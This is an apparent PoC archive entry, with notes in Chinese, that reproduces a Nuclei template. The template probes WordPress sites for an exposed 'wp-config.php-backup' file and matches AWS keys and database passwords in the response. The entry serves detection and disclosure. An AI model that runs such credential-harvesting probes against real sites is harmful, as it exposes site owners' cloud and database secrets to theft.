---
title: 'wpconfig-aws-keys: AWS S3 keys Leak'
cve: ''
severity: 高危
type: ''
vendor: ''
product: wpconfig-aws-keys
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/wpconfig-aws-keys.yaml
biupoc_url: https://poc.biu.life/ti/d0uoHiPsCpExDN5BFWj0EJQDNFaaLxOh971oGEEsR-9zE3J9q7vQflgQpXeghcHBlLdWwgRm3Dk
references:
- https://www.akto.io/test/aws-s3-keys-leak
- https://cybernews.com/security/aws-cloud-storage-bucket-ransomware-attacks/
- https://medium.com/swlh/aws-access-keys-leak-in-github-repository-and-some-improvements-in-amazon-reaction-cc2e20e89003
- https://wordpress.org/support/topic/dont-show-s3-keys-in-source-code-someone-else-could-access-the-entire-bucket/
- https://aws.amazon.com/blogs/security/what-to-do-if-you-inadvertently-expose-an-aws-access-key/
- https://cloudsecurityalliance.org/articles/how-an-exposed-aws-access-key-can-lead-to-full-account-takeover
---

# wpconfig-aws-keys: AWS S3 keys Leak

> 数据来源：[BiuPoC](https://poc.biu.life/ti/d0uoHiPsCpExDN5BFWj0EJQDNFaaLxOh971oGEEsR-9zE3J9q7vQflgQpXeghcHBlLdWwgRm3Dk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wpconfig-aws-keys
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AWS S3 keys are exposed.

## PoC

```yaml
id: wpconfig-aws-keys

info:
  name: AWS S3 keys Leak
  author: r12w4n
  severity: high
  description: AWS S3 keys are exposed.
  metadata:
    max-request: 2
  tags: aws,s3,wordpress,disclosure,exposure,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-config.php-backup'
      - "{{BaseURL}}/%c0"

    matchers:
      - type: word
        words:
          - 'access-key-id'
          - 'secret-access-key'
          - 'DB_NAME'
          - 'DB_PASSWORD'
        condition: and
        part: body
# digest: 4b0a00483046022100d6f5cd69127f77da5d4f14355aea61fb8d15b8468991c5c797257ab4ea20d8910221008a7a537b042f322ae87b3a4533b380b4a486285ec9bba49ffa8dd1d074b299ea:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wpconfig-aws-keys-aws-s3-keys-leak.yaml`](../../pocs/2025/2025_wpconfig-aws-keys-aws-s3-keys-leak.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/wpconfig-aws-keys.yaml
- https://www.akto.io/test/aws-s3-keys-leak
- https://cybernews.com/security/aws-cloud-storage-bucket-ransomware-attacks/
- https://medium.com/swlh/aws-access-keys-leak-in-github-repository-and-some-improvements-in-amazon-reaction-cc2e20e89003
- https://wordpress.org/support/topic/dont-show-s3-keys-in-source-code-someone-else-could-access-the-entire-bucket/
- https://aws.amazon.com/blogs/security/what-to-do-if-you-inadvertently-expose-an-aws-access-key/
- https://cloudsecurityalliance.org/articles/how-an-exposed-aws-access-key-can-lead-to-full-account-takeover
